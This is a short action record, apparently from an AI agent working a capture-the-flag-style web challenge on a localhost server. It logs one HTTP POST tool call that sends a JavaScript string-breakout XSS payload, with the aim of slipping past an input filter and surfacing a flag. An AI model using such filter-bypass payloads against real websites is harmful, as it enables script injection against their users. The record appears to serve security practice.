# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试JS字符串逃逸payload是否绕过过滤并触发执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证';throw'XSS'//是否消除Sorry提示并在响应中保留可执行结构","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"Sorry","method":"POST","post-params":"name=';throw'XSS'//","redirect-times":3,"regexp-match":"(?i)(flag|throw|XSS)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"测试JS字符串逃逸payload是否绕过过滤并触发执行","identifier":"test_js_string_breakout_xss","next_movements":[{"id":"test_non_tag_xss_primitive","op":"doing"}]}
```

